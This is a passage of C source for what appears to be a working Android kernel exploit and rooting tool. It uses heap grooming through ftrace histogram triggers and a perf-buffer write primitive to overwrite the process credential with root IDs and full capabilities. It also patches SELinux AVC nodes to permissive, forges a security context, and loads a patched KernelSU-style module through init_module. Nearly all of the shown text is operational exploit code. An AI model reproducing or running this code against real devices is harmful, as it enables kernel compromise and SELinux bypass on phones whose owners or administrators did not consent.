		memcpy(&ro, d + rbase + i, 8);
		memcpy(&ri, d + rbase + i + 8, 8);
		if (ro == 0x19c) {
			if ((ri & 0xffffffffULL) != 283 ||
			    (ri >> 32) != 2048)
				goto no;
			rent = rbase + i;
			found++;
		}
	}
	if (found != 1)
		goto no;
	put_le32(d + o1, 0x1400002c);
	put_le32(d + o2, 0xd503201f);
	memset(d + rent + 8, 0, 16); /* r_info = R_AARCH64_NONE, r_addend = 0 */
	put_le32(d + o3, (uint32_t)g_mgr_uid);
	snprintf(outp, on, "%s/manager.fast.ko", out_dir);
	fd = open(outp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
	if (fd < 0)
		goto no;
	off = 0;
	while (off < len) {
		ssize_t n = write(fd, d + off, len - off);
		if (n <= 0)
			break;
		off += (size_t)n;
	}
	close(fd);
	if (off != len) {
		unlink(outp);
		goto no;
	}
	free(d);
	g_fastpatched = 1;
	return 1;
no:
	free(d);
	return 0;
}

static int start_kopatch(void)
{
	char ko_in[512], ko_use[512], syms[512], kop[512], logp[512], rel[128], slide_str[32];
	if (meta_value(g_bundle_dir, "RELEASE", rel, sizeof rel) != 0) {
		logf("  bundle meta RELEASE missing\n");
		return -1;
	}
	snprintf(ko_in, sizeof ko_in, "%s/manager.ko", g_bundle_dir);
	snprintf(syms, sizeof syms, "%s/syms.txt", g_bundle_dir);
	snprintf(kop, sizeof kop, "%s/kopatch", g_bundle_dir);
	if (access(ko_in, R_OK) || access(syms, R_OK) || access(kop, X_OK)) {
		logf("  bundle incomplete: ko=%d syms=%d kopatch=%d\n",
		     access(ko_in, R_OK) != 0, access(syms, R_OK) != 0,
		     access(kop, X_OK) != 0);
		return -1;
	}
	if (!g_out_dir)
		g_out_dir = "/data/local/tmp/exprmgr/out";
	(void)mkdir(g_out_dir, 0700);
	int fp = fastpatch_ko(g_bundle_dir, g_out_dir, ko_use, sizeof ko_use);
	if (fp < 0)
		return -1;
	if (!fp)
		snprintf(ko_use, sizeof ko_use, "%s", ko_in);
	logf("bundle: fastpatch=%d uid=%d ko=%s\n", fp, g_mgr_uid,
	     fp ? "manager.fast.ko" : "manager.ko");
	snprintf(g_kopatch_ko_in, sizeof g_kopatch_ko_in, "%s", ko_use);
	snprintf(g_kopatch_syms, sizeof g_kopatch_syms, "%s", syms);
	snprintf(g_kopatch_rel, sizeof g_kopatch_rel, "%s", rel);
	snprintf(g_ko_path, sizeof g_ko_path, "%s/ko.patched.ko", g_out_dir);
	snprintf(logp, sizeof logp, "%s/kopatch.log", g_out_dir);
	snprintf(slide_str, sizeof slide_str, "0x%llx",
		 (unsigned long long)g_slide);
	snprintf(g_kopatch_slide, sizeof g_kopatch_slide, "%s", slide_str);
	pid_t pid = fork();
	if (pid < 0) {
		logf("  bundle fork failed errno=%d\n", errno);
		return -1;
	}
	if (pid == 0) {
		long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
		int c = (g_cpu + 1) % (ncpu > 0 ? (int)ncpu : 1);
		cpu_set_t cs;
		CPU_ZERO(&cs);
		CPU_SET(c, &cs);
		(void)sched_setaffinity(0, sizeof cs, &cs);
		int fd = open(logp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
		if (fd >= 0) {
			dup2(fd, STDOUT_FILENO);
			dup2(fd, STDERR_FILENO);
			if (fd > 2)
				close(fd);
		}
		setenv("PATH", "/system/bin:/system/xbin:/system_ext/bin", 1);
		setenv("KO_PATCH_TRACK", "0", 1);
		setenv("KO_PATCH_SKIP_HB", "1", 1);
		char *av[] = { kop, ko_use, g_ko_path, syms, slide_str, rel,
			       (char *)"--no-verify", (char *)"--no-track",
			       (char *)"--flavor", (char *)"ksu", NULL };
		execv(kop, av);
		_exit(127);
	}
	g_kopatch_pid = pid;
	logf("bundle: kopatch pid=%d slide=%#llx\n", (int)pid,
	     (unsigned long long)g_slide);
	return 0;
}

static int kopatch_log_ok(char *buf, size_t n)
{
	char lp[512];
	snprintf(lp, sizeof lp, "%s/kopatch.log", g_out_dir);
	int m = read_file(lp, buf, (int)n);
	return m > 0 && strstr(buf, "PATCHED=") && strstr(buf, "MISSING=0");
}
static int kopatch_run_sync(const char *syms, const char *tag)
{
	char kop[512], logp[512];
	snprintf(kop, sizeof kop, "%s/kopatch", g_bundle_dir);
	snprintf(logp, sizeof logp, "%s/kopatch.log", g_out_dir);
	pid_t pid = fork();
	if (pid < 0)
		return -1;
	if (pid == 0) {
		widen_affinity();
		int fd = open(logp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
		if (fd >= 0) {
			dup2(fd, STDOUT_FILENO);
			dup2(fd, STDERR_FILENO);
			if (fd > 2)
				close(fd);
		}
		setenv("PATH", "/system/bin:/system/xbin:/system_ext/bin", 1);
		setenv("KO_PATCH_TRACK", "0", 1);
		setenv("KO_PATCH_SKIP_HB", "1", 1);
		char *av[] = { kop, g_kopatch_ko_in, g_ko_path, (char *)syms,
			       g_kopatch_slide, g_kopatch_rel, NULL };
		execv(kop, av);
		_exit(127);
	}
	int st = 0;
	while (waitpid(pid, &st, 0) < 0 && errno == EINTR) {}
	int rc = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
	char buf[4096];
	int ok = kopatch_log_ok(buf, sizeof buf);
	logf("  kopatch %s syms=%s rc=%d patched=%d\n", tag, syms, rc, ok);
	return ok ? 0 : -1;
}
static int finish_kopatch(void)
{
	if (g_kopatch_pid <= 0)
		return 0;
	int st = 0;
	pid_t r = waitpid(g_kopatch_pid, &st, 0);
	g_kopatch_pid = -1;
	int rc = (r > 0 && WIFEXITED(st)) ? WEXITSTATUS(st) : -1;
	char buf[4096];
	int ok = kopatch_log_ok(buf, sizeof buf);
	if (rc == 0 && ok) {
		logf("  kopatch ok (patched=%d)\n", ok);
		return 0;
	}
	logf("  kopatch compact failed rc=%d patched=%d\n", rc, ok);
	if (g_bundle_dir) {
		char full[512];
		snprintf(full, sizeof full, "%s/syms.full.txt", g_bundle_dir);
		if (access(full, R_OK) == 0 &&
		    strcmp(full, g_kopatch_syms) != 0) {
			unlink(g_ko_path);
			return kopatch_run_sync(full, "full");
		}
	}
	return -1;
}

/* Load the patched manager LKM.  Memory image path uses init_module() so the
 * kernel does not have to read the file; fall back to finit_module otherwise. */
static int load_manager_ko(int use_mem)
{
	errno = 0;
	if (!use_mem) {
		int fd = (xko_fd >= 0) ? xko_fd :
			 open(g_ko_path[0] ? g_ko_path : "/data/local/tmp/x.ko",
			      O_RDONLY | O_CLOEXEC);
		if (fd < 0) {
			logf("  ko open failed errno=%d\n", errno);
			return -1;
		}
		int fr = (int)syscall(SYS_finit_module, fd, g_ksu_params, 0);
		int fe = errno;
		if (fd != xko_fd)
			close(fd);
		logf("finit_module(permissive): r=%d errno=%d params='%s'\n",
		     fr, fe, g_ksu_params);
		return (fr == 0 || (fr == -1 && fe == EEXIST)) ? 0 : -1;
	}
	int fd = open(g_ko_path, O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		logf("  ko open failed errno=%d\n", errno);
		return -1;
	}
	struct stat st;
	if (fstat(fd, &st) != 0 || st.st_size <= 0) {
		logf("  ko stat failed errno=%d\n", errno);
		close(fd);
		return -1;
	}
	size_t len = (size_t)st.st_size;
	uint8_t *img = malloc(len);
	if (!img) {
		close(fd);
		return -1;
	}
	size_t got = 0;
	while (got < len) {
		ssize_t r = read(fd, img + got, len - got);
		if (r <= 0)
			break;
		got += (size_t)r;
	}
	close(fd);
	if (got != len) {
		logf("  ko read short %zu/%zu\n", got, len);
		free(img);
		return -1;
	}
	errno = 0;
	int fr = (int)syscall(SYS_init_module, img, len, g_ksu_params);
	int fe = errno;
	free(img);
	logf("init_module(permissive): r=%d errno=%d len=%zu params='%s'\n",
	     fr, fe, len, g_ksu_params);
	if (fr == 0 || (fr == -1 && fe == EEXIST))
		return 0;
	/* fallback: kernel reads the file directly */
	fd = open(g_ko_path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	errno = 0;
	fr = (int)syscall(SYS_finit_module, fd, g_ksu_params, 0);
	fe = errno;
	close(fd);
	logf("finit_module fallback: r=%d errno=%d\n", fr, fe);
	return (fr == 0 || (fr == -1 && fe == EEXIST)) ? 0 : -1;
}

/* C launcher forked in the ksu domain right after the module load.
 * Pure C avoids shell/pidof/readlink forks in the takeover path: scan
 * /proc for Nova, force-stop a stale instance, start the known alias, wait
 * for the new pid, verify /proc/<pid>/fd has [ksu_driver], write fd.out /
 * fd.rc / .launched / .launch_comp, then reap the cmd child. */
static pid_t enf_scan_nova(void)
{
	DIR *d = opendir("/proc");
	if (!d)
		return -1;
	pid_t exact = -1, sub = -1;
	const char *pkg = g_mgr_pkg;
	size_t plen = strlen(pkg);
	struct dirent *de;
	while ((de = readdir(d))) {
		if (!isdigit((unsigned char)de->d_name[0]))
			continue;
		pid_t pid = (pid_t)atoi(de->d_name);
		if (pid <= 1)
			continue;
		char p[64], buf[256];
		snprintf(p, sizeof p, "/proc/%d/cmdline", pid);
		int fd = open(p, O_RDONLY | O_CLOEXEC);
		if (fd < 0)
			continue;
		ssize_t n = read(fd, buf, sizeof buf - 1);
		close(fd);
		if (n <= 0)
			continue;
		buf[n] = 0;
		size_t len = strlen(buf);
		if (len == plen && strcmp(buf, pkg) == 0) {
			exact = pid;
			break;
		}
		if (len > plen && strncmp(buf, pkg, plen) == 0 && buf[plen] == ':' && sub < 0)
			sub = pid;
	}
	closedir(d);
	return exact > 0 ? exact : sub;
}
static int enf_has_ksu_fd(pid_t pid, int *outfd)
{
	char dir[64], p[128], target[256];
	snprintf(dir, sizeof dir, "/proc/%d/fd", pid);
	DIR *d = opendir(dir);
	if (!d)
		return -1;
	struct dirent *de;
	int found = -1;
	while ((de = readdir(d))) {
		if (de->d_name[0] == '.')
			continue;
		snprintf(p, sizeof p, "/proc/%d/fd/%s", pid, de->d_name);
		ssize_t n = readlink(p, target, sizeof target - 1);
		if (n <= 0)
			continue;
		target[n] = 0;
		if (strstr(target, "[ksu_driver]")) {
			found = atoi(de->d_name);
			break;
		}
	}
	closedir(d);
	if (found >= 0 && outfd)
		*outfd = found;
	return found;
}
static int enf_run_cmd(char *const av[])
{
	pid_t p = fork();
	if (p == 0) {
		int fd = open("/dev/null", O_RDWR);
		if (fd >= 0) {
			dup2(fd, 1);
			dup2(fd, 2);
			if (fd > 2)
				close(fd);
		}
		execv("/system/bin/cmd", av);
		_exit(127);
	}
	if (p < 0)
		return -1;
	int st;
	while (waitpid(p, &st, 0) < 0 && errno == EINTR) {}
	return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}
static void enf_write_file(const char *path, const char *s)
{
	int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
	if (fd >= 0) {
		size_t l = strlen(s);
		(void)!write(fd, s, l);
		close(fd);
	}
}
static int enf_launcher_child(const char *out)
{
	const char *COMP = g_mgr_comp;
	const char *pkg = g_mgr_pkg;
	char path[512], line[256];
	double t0 = now_ms();
	pid_t old = enf_scan_nova();
	if (old > 0) {
		char *av[] = { "cmd", "activity", "force-stop", (char *)pkg, NULL };
		enf_run_cmd(av);
		for (int i = 0; i < 300; i++) {
			if (enf_scan_nova() <= 0)
				break;
			usleep(1000);
		}
	}
	double t1 = now_ms();
	pid_t sp = fork();
	if (sp == 0) {
		int fd = open("/dev/null", O_RDWR);
		if (fd >= 0) {
			dup2(fd, 1);
			dup2(fd, 2);
			if (fd > 2)
				close(fd);
		}
		if (COMP && COMP[0]) {
			execl("/system/bin/cmd", "cmd", "activity", "start-activity",
			      "-n", COMP, (char *)NULL);
		} else {
			execl("/system/bin/monkey", "monkey", "-p", pkg, "-c",
			      "android.intent.category.LAUNCHER", "1", (char *)NULL);
		}
		_exit(127);
	}
	double t2 = now_ms();
	pid_t np = -1;
	for (int i = 0; i < 250; i++) {
		pid_t x = enf_scan_nova();
		if (x > 0 && x != old) {
			np = x;
			break;
		}
		usleep(2000);
	}
	int kfd = -1;
	for (int i = 0; i < 50; i++) {
		if (np > 0 && enf_has_ksu_fd(np, &kfd) >= 0)
			break;
		if (np <= 0)
			np = enf_scan_nova();
		usleep(2000);
	}
	double t3 = now_ms();
	if (kfd >= 0)
		snprintf(line, sizeof line, "already has ksu fd %d pid=%d\n", kfd, np);
	else
		snprintf(line, sizeof line, "no ksu fd pid=%d\n", np);
	snprintf(path, sizeof path, "%s/fd.out", out);
	enf_write_file(path, line);
	snprintf(path, sizeof path, "%s/fd.rc", out);
	enf_write_file(path, kfd >= 0 ? "0\n" : "1\n");
	snprintf(path, sizeof path, "%s/.launched", out);
	snprintf(line, sizeof line, "done f=%.0f s=%.0f p=%.0f\n", t1 - t0, t2 - t1, t3 - t2);
	enf_write_file(path, line);
	snprintf(path, sizeof path, "%s/.launch_comp", out);
	enf_write_file(path, COMP);
	if (sp > 0) {
		int st;
		while (waitpid(sp, &st, 0) < 0 && errno == EINTR) {}
	}
	return kfd >= 0 ? 0 : 1;
}
static pid_t enf_spawn_launcher(void)
{
	const char *out = g_out_dir ? g_out_dir : "/data/local/tmp/exprmgr/out";
	pid_t p = fork();
	if (p == 0) {
		widen_affinity();
		int r = enf_launcher_child(out);
		_exit(r);
	}
	return p;
}

/* ---- enforcing route: AVC node flip through the 24B writer ----
 *
 * With the real shell tsec kept in place (uid/euid/fsuid=0 + full caps are
 * patched by Round 1), the remaining SELinux gates for init_module() are
 * two AVC deny nodes on (shell, shell):
 *   capable(CAP_SYS_MODULE)        -> SECCLASS_CAPABILITY (5), bit 16
 *   security_kernel_load_data      -> SECCLASS_SYSTEM (4), module_load
 * tiny init_module probes create the missing nodes via avc_perm_nonode ->
 * avc_compute_av -> avc_insert -> avc_alloc_node, whose kmem_cache_alloc
 * pointer we read from the trace buffer (CS_AVC_NEW).  A 24B perf sample
 * at node+12 sets avd.flags = AVD_FLAGS_PERMISSIVE (1) so the next probe's
 * avc_denied() calls avc_update_node(GRANT) and persists the permission. */
static int enf_probe_tiny(uint64_t *nodes, int max, int *nnew, int *err_out)
{
	uint8_t tiny[64];
	memset(tiny, 0, sizeof tiny);
	drain();
	errno = 0;
	long r = syscall(SYS_init_module, tiny, sizeof tiny, "");
	int e = errno;
	drain();
	int c = 0;
	for (int i = 0; i < g_kn; i++) {
		struct krec *k = &g_k[i];
		if (k->ev == g_ev_kcache && k->req == 72) {
			uint64_t low = k->cs & 0x1FFFFFULL;
			logf("    avc72 ptr=%#llx low=%#llx\n",
			     (unsigned long long)k->ptr, (unsigned long long)low);
			if (low == CS_AVC_NEW && c < max)
				nodes[c++] = k->ptr;
		}
	}
	*nnew = c;
	*err_out = e;
	return (int)r;
}

/* Raise /sys/fs/selinux/avc/cache_threshold before the module load.  On a
 * fresh boot the AVC cache sits near its 512-entry threshold, so each new
 * avc_node allocation triggers avc_reclaim_node(), which can evict the
 * just-flipped (shell,shell,system:module_load) node during the quiesce
 * window; the following init_module then allocates and caches a fresh denied
 * node while kmem tracing is off, so the retry loop cannot find it.  The
 * selinuxfs write needs its own FILE write and SECURITY__SETSECPARAM AVC
 * nodes; flip them the same way as the module-load nodes.  Best effort: if
 * the write cannot be made to work, fall back to the normal flow. */
static int enf_flip_new_nodes(writer_t *w, const uint64_t regs_flip[15])
{
	int flipped = 0;
	for (int i = g_kn - 1; i >= 0; i--) {
		struct krec *k = &g_k[i];
		if (k->ev == g_ev_kcache && k->req == 72 &&
		    (k->cs & 0x1FFFFFULL) == CS_AVC_NEW) {
			int offx = 0;
			if (write_one_target(w, k->ptr + 12, regs_flip, &offx) == 0)
				flipped++;
		}
	}
	return flipped;
}
static int enf_avc_thresh_open(writer_t *w, const uint64_t regs_flip[15])
{
	const char *path = "/sys/fs/selinux/avc/cache_threshold";
	for (int round = 0; round < 16; round++) {
		drain();
		errno = 0;
		int fd = open(path, O_WRONLY | O_CLOEXEC);
		int e = errno;
		drain();
		if (fd >= 0)
			return fd;
		int flipped = enf_flip_new_nodes(w, regs_flip);
		logf("  avcthresh open round=%d errno=%d flip=%d\n", round, e, flipped);
		if (!flipped) {
			usleep(200);
			if (round >= 3)
				break;
		}
	}
	return -1;
}
static int enf_avc_thresh_write(int fd, const char *val, writer_t *w,
				const uint64_t regs_flip[15])
{
	size_t len = strlen(val);
	for (int round = 0; round < 16; round++) {
		drain();
		errno = 0;
		ssize_t r = write(fd, val, len);
		int e = errno;
		drain();
		if (r == (ssize_t)len)
			return 0;
		int flipped = enf_flip_new_nodes(w, regs_flip);
		logf("  avcthresh write round=%d r=%zd errno=%d flip=%d\n",
		     round, r, e, flipped);
		if (!flipped) {
			usleep(200);
			if (round >= 3)
				break;
		}
	}
	return -1;
}
static void enf_raise_avc_threshold(writer_t *w, const uint64_t regs_flip[15])
{
	char b[32];
	memset(b, 0, sizeof b);
	int n = read_file("/sys/fs/selinux/avc/cache_threshold", b, sizeof b - 1);
	int cur = n > 0 ? atoi(b) : -1;
	if (cur >= 4096) {
		logf("  avcthresh already %d\n", cur);
		return;
	}
	int fd = enf_avc_thresh_open(w, regs_flip);
	if (fd < 0) {
		logf("  avcthresh open failed; continue without raising (cur=%d)\n", cur);
		return;
	}
	if (enf_avc_thresh_write(fd, "4096", w, regs_flip) == 0) {
		g_avc_thresh_raised = 1;
		logf("  avcthresh raised %d -> 4096\n", cur);
	} else {
		logf("  avcthresh write failed; continue (cur=%d)\n", cur);
	}
	close(fd);
}

static int enf_avc_ensure(writer_t *w, const uint64_t regs_flip[15])
{
	int flips = 0, waits = 0;
	for (int round = 0; round < 400; round++) {
		uint64_t nodes[8];
		int nn = 0, e = 0;
		int r = enf_probe_tiny(nodes, 8, &nn, &e);
		if (r == 0 || (r == -1 && e != EPERM && e != EACCES)) {
			logf("enf probe PASS round=%d r=%d errno=%d flips=%d waits=%d\n",
			     round, r, e, flips, waits);
			return 0;
		}
		if (nn > 0) {
			uint64_t node = nodes[nn - 1];
			int offx = 0;
			if (write_one_target(w, node + 12, regs_flip, &offx) == 0) {
				flips++;
				logf("enf flip #%d node=%#llx round=%d probe_errno=%d\n",
				     flips, (unsigned long long)node, round, e);
			} else {
				logf("enf flip FAIL node=%#llx round=%d\n",
				     (unsigned long long)node, round);
			}
			continue;
		}
		waits++;
		if (waits <= 5 || (waits % 100) == 0)
			logf("enf probe cached round=%d r=%d errno=%d waits=%d\n",
			     round, r, e, waits);
		usleep(200);
	}
	logf("enf avc ensure FAILED (flips=%d waits=%d)\n", flips, waits);
	return -1;
}

int main(int argc, char **argv)
{
	int selftest = 0, probe_only = 0, groom_only = 0, rmtest = 0, slide_only = 0;
	const char *xko_path = "/data/local/tmp/x.ko";
	const char *gate_path = NULL;
	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--selftest")) selftest = 1;
		else if (!strcmp(argv[i], "--probe")) probe_only = 1;
		else if (!strcmp(argv[i], "--groomtest")) groom_only = 1;
		else if (!strcmp(argv[i], "--rmtest")) rmtest = 1;
		else if (!strcmp(argv[i], "--slide")) slide_only = 1;
		else if (!strcmp(argv[i], "--kprobe")) g_kprobe = 1;
		else if (!strcmp(argv[i], "--inittrace")) g_inittrace = 1;
		else if (!strcmp(argv[i], "--enfroute")) g_enfroute = 1;
		else if (!strcmp(argv[i], "--enftest") && i + 1 < argc) g_enftest_ko = argv[++i];
		else if (!strcmp(argv[i], "--sid") && i + 1 < argc) g_fake_sid = atoi(argv[++i]);
		else if (!strcmp(argv[i], "--bundle") && i + 1 < argc) g_bundle_dir = argv[++i];
		else if (!strcmp(argv[i], "--out") && i + 1 < argc) g_out_dir = argv[++i];
		else if (!strcmp(argv[i], "--xko") && i + 1 < argc) xko_path = argv[++i];
		else if (!strcmp(argv[i], "--xko-params") && i + 1 < argc) {
			snprintf(g_ksu_params, sizeof g_ksu_params, "%s", argv[++i]);
		}
		else if (!strcmp(argv[i], "--ksud") && i + 1 < argc) g_ksud_path = argv[++i];
		else if (!strcmp(argv[i], "--mgr-pkg") && i + 1 < argc) g_mgr_pkg = argv[++i];
		else if (!strcmp(argv[i], "--mgr-comp") && i + 1 < argc) g_mgr_comp = argv[++i];
		else if (!strcmp(argv[i], "--mgr-uid") && i + 1 < argc) g_mgr_uid = atoi(argv[++i]);
		else if (!strcmp(argv[i], "--no-launch")) g_no_launch = 1;
		else if (!strcmp(argv[i], "--gate") && i + 1 < argc) gate_path = argv[++i];
	}
	if (g_bundle_dir && !g_ksud_path) {
		snprintf(g_ksud_buf, sizeof g_ksud_buf, "%s/ksud", g_bundle_dir);
		g_ksud_path = g_ksud_buf;
	}
	if (gate_path) {
		struct stat st;
		while (stat(gate_path, &st) != 0)
			usleep(1000);
	}
	if (getenv("EXPR_FDEBUG"))
		g_fill_debug = 1;
	g_tid = (int)syscall(SYS_gettid);
	g_cpu = pick_cpu();
	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(g_cpu, &set);
	if (sched_setaffinity(0, sizeof set, &set) != 0)
		logf("warn: sched_setaffinity(%d): %s\n", g_cpu, strerror(errno));
	{
		sigset_t blk;
		sigfillset(&blk);
		sigprocmask(SIG_BLOCK, &blk, NULL);
	}

	mark("start");
	if (g_kprobe)
		setup_kprobe();
	int rc = 0;
	int need_xko = !selftest && !probe_only && !groom_only && !rmtest &&
		       !slide_only && !g_bundle_dir && !g_enftest_ko;
	if (stage0(need_xko, xko_path) != 0) { rc = 1; goto out; }
	mark("stage0");

	if (rmtest) {
		/* short-name T1/T2 pair (no overflow) to validate safe twin removal */
		char st1[] = "hist:keys=common_pid:v=size";
		errno = 0;
		ssize_t w = write(trigger_fd, st1, strlen(st1));
		logf("rmtest: T1 len=%zu -> %zd errno=%d\n", strlen(st1), w, errno);
		if (w == (ssize_t)strlen(st1))
			add_clean_t1(st1);
		char st2[] = "hist:keys=common_pid:w=3+$v";
		errno = 0;
		w = write(trigger_fd, st2, strlen(st2));
		logf("rmtest: T2 len=%zu -> %zd errno=%d\n", strlen(st2), w, errno);
		if (w == (ssize_t)strlen(st2))
			add_clean_t2("w");
		goto out;
	}

	uint64_t cred = 0, tsec = 0;
	if (stage1(&cred, &tsec) != 0) { rc = 2; goto out; }
	mark("stage1");
	if (slide_only) {
		logf("SLIDE=%#llx\n", (unsigned long long)g_slide);
		rc = 0;
		goto out;
	}
	if (g_bundle_dir && start_kopatch() != 0) {
		rc = 60;
		goto out;
	}
	/* Must run before open_perf(): the cleaner child must not hold a
	 * reference to the perf file (see start_cleaner()). */
	if (g_fake_sid)
		start_cleaner();

	int perf0 = open_perf(0x7fff); /* 136B: X0..X14 */
	int perf1 = open_perf(0x1);    /* 24B: X0 */
	if (perf0 < 0 || perf1 < 0) { rc = 3; goto out; }
	g_perf0 = perf0;
	g_perf1 = perf1;
	mark("perf_open");
	logf("cred=%#llx tsec=%#llx tid=%d cpu=%d\n",
	     (unsigned long long)cred, (unsigned long long)tsec, g_tid, g_cpu);

	if (probe_only)
		goto out;

	/* ---------- Round 1: 136B perf buffer -> cred ---------- */
	if (cred < 0x68) { rc = 4; goto out; }
	uint8_t name1[278];
	make_name(name1, 'J');
	if (do_t1(name1) != 0) { rc = 4; goto out; }
	if (fill_and_probe() != 0) { rc = 40; goto out; }
	mark("r1_groom");
	if (groom_only) {
		close_round_fds();
		goto out;
	}
	void *map0 = NULL;
	uint64_t slot2_0 = 0;
	uint64_t v_cred = cred - 0x68;
	if (six_step(name1, "a", v_cred, perf0, &map0, &slot2_0) != 0) { rc = 5; goto out; }
	mark("r1_six");
	if (g_enfroute) {
		/* Enforcing route: read the module image (bundle patched ko or
		 * the --enftest module) while the real shell cred is still in
		 * place.  finish_kopatch() has been running in parallel with
		 * the Round 1 grooming. */
		if (g_bundle_dir) {
			if (finish_kopatch() != 0) { rc = 58; goto out; }
			mark("kopatch");
		}
		const char *kp = g_bundle_dir ? g_ko_path : g_enftest_ko;
		if (!kp || preload_ko(kp, &g_enftest_img, &g_enftest_len) != 0) {
			rc = 61;
			goto out;
		}
	} else if (g_enftest_ko) {
		/* Preload the test module while the real shell SID can still read
		 * files; after the fake-SID cred write the open would be denied. */
		if (preload_ko(g_enftest_ko, &g_enftest_img, &g_enftest_len) != 0) {
			rc = 61;
			goto out;
		}
	}
	writer_t w0 = { perf0, 136, 0, slot2_0, map0 };
	uint64_t regs_cred[15];
	memset(regs_cred, 0, sizeof regs_cred);
	/* uid=2, gid=0, euid=2, fsuid=0, full caps.  euid=2 puts the
	 * post-cred round's inotify instances in an unused ucount bucket;
	 * capabilities still satisfy commoncap, and fsuid=0 can open the
	 * selinuxfs enforce file. */
	regs_cred[1] = 2;
	regs_cred[5] = regs_cred[6] = regs_cred[7] = CAPS;
	if (g_fake_sid) {
		uint64_t sid = (uint64_t)(uint32_t)g_fake_sid;
		/* fake task_security_struct at cred+0x50 (cap_ambient):
		 * osid/sid in regs[8], exec/create/keycreate/sockcreate = 0;
		 * keyring pointers at +0x60..+0x7f zeroed; cred->security
		 * points at cred+0x50. */
		regs_cred[8] = (sid << 32) | sid;
		regs_cred[9] = regs_cred[10] = regs_cred[11] = 0;
		regs_cred[12] = regs_cred[13] = 0;
		regs_cred[14] = cred + 0x50;
	} else {
		regs_cred[14] = tsec;
	}
	int off0 = 0;
	if (write_one_target(&w0, cred, regs_cred, &off0) != 0) { rc = 6; goto out; }
	if (w0.fd < 0) g_perf0 = -1; /* already closed+unmapped in sample_batch */
	mark("r1_cred_write");
	logf("after cred write: uid=%d euid=%d (off=%#x)\n", getuid(), geteuid(), off0);
	close_round_fds();
	if (g_enftest_ko && !g_enfroute) {
		char ctx[128];
		int n = read_file("/proc/self/attr/current", ctx, sizeof ctx);
		if (n > 0) { char *nl = strchr(ctx, '\n'); if (nl) *nl = 0; }
		logf("enftest: ctx=%s enforce=%d\n", n > 0 ? ctx : "?",
		     read_int_file("/sys/fs/selinux/enforce", -1));
		{
			struct { uint32_t version; int pid; } hdr;
			uint32_t cdata[6] = {0, 0, 0, 0, 0, 0};
			hdr.version = 0x20080522; hdr.pid = 0;
			long cg = syscall(SYS_capget, &hdr, cdata);
			logf("enftest capget r=%ld eff=%#x:%#x perm=%#x:%#x inh=%#x:%#x\n",
			     cg, cdata[0], cdata[3], cdata[1], cdata[4],
			     cdata[2], cdata[5]);
			errno = 0;
			long dm = syscall(SYS_delete_module, "nosuchmod", 0x800);
			logf("enftest delete_module r=%ld errno=%d\n", dm, errno);
			errno = 0;
			long sh = syscall(SYS_settimeofday, 0, 0);
			logf("enftest settimeofday r=%ld errno=%d\n", sh, errno);
		}
		uint8_t tiny[64];
		memset(tiny, 0, sizeof tiny);
		errno = 0;
		long trc = syscall(SYS_init_module, tiny, sizeof tiny, "");
		logf("enftest tiny init_module: r=%ld errno=%d\n", trc, errno);
		{
			drain();
			logf("enftest drain1: bytes=%d recs=%d ev=%d kn=%d\n",
			     g_read_bytes, g_seen_recs, g_seen_ev, g_kn);
			int nav = 0;
			for (int i = 0; i < g_kn; i++) {
				struct krec *k = &g_k[i];
				if (k->ev == g_ev_kcache && k->req == 72) {
					logf("    avc72 ptr=%#llx low=%#llx\n",
					     (unsigned long long)k->ptr,
					     (unsigned long long)(k->cs & 0x1FFFFFULL));
					nav++;
				}
			}
			logf("enftest drain1 avc72=%d\n", nav);
		}
		{
			int pf = open_perf(0x1);
			int pe = errno;
			int en = -1, ee = 0, dis = -1, de = 0;
			if (pf >= 0) {
				errno = 0;
				en = ioctl(pf, PERF_EVENT_IOC_ENABLE, 0);
				ee = errno;
				errno = 0;
				dis = ioctl(pf, PERF_EVENT_IOC_DISABLE, 0);
				de = errno;
				close(pf);
			}
			logf("enftest sidperf: open=%d/%d en=%d/%d dis=%d/%d\n",
			     pf, pe, en, ee, dis, de);
		}
		long lr = -999;
		int le = 0;
		if (g_enftest_img && g_enftest_len) {
			errno = 0;
			lr = syscall(SYS_init_module, g_enftest_img, g_enftest_len,
				     "allow_shell=1");
			le = errno;
			logf("enftest init_module ko: r=%ld errno=%d len=%zu\n",
			     lr, le, g_enftest_len);
			n = read_file("/proc/self/attr/current", ctx, sizeof ctx);
			if (n > 0) { char *nl = strchr(ctx, '\n'); if (nl) *nl = 0; }
			logf("enftest post ctx=%s uid=%d euid=%d\n",
			     n > 0 ? ctx : "?", getuid(), geteuid());
		}
		rc = (lr == 0 || (lr == -1 && le == EEXIST)) ? 0 : (100 + (le & 0x7f));
		goto out;
	}

	if (selftest) {
		/* Round 2: 24B perf buffer -> write known cred fields, verify retarget */
		uint8_t name2[278];
		make_name(name2, 'K');
		if (do_t1(name2) != 0) { rc = 8; goto out; }
		if (fill_and_probe() != 0) { rc = 41; goto out; }
		mark("r2_groom");
		void *map1 = NULL;
		uint64_t slot2_1 = 0;
		uint64_t t0 = cred + 8;
		uint64_t v0 = t0 - 0x10;
		if (six_step(name2, "b", v0, perf1, &map1, &slot2_1) != 0) { rc = 9; goto out; }
		mark("r2_six");
		writer_t w1 = { perf1, 24, 0, slot2_1, map1 };
		uint64_t regs_24[15];
		memset(regs_24, 0, sizeof regs_24);
		int off1 = 0;
		if (write_one_target(&w1, t0, regs_24, &off1) != 0) { rc = 10; goto out; }
		logf("selftest target1: uid=%d euid=%d off=%#x head=%llu\n",
		     getuid(), geteuid(), off1, (unsigned long long)w1.head);
		uint64_t t1 = cred + 0x10;
		if (write_one_target(&w1, t1, regs_24, &off1) != 0) { rc = 11; goto out; }
		logf("selftest target2: uid=%d euid=%d off=%#x head=%llu\n",
		     getuid(), geteuid(), off1, (unsigned long long)w1.head);
		uint64_t t2 = cred + 0x18;
		if (write_one_target(&w1, t2, regs_24, &off1) != 0) { rc = 12; goto out; }
		logf("selftest target3: uid=%d euid=%d off=%#x head=%llu\n",
		     getuid(), geteuid(), off1, (unsigned long long)w1.head);
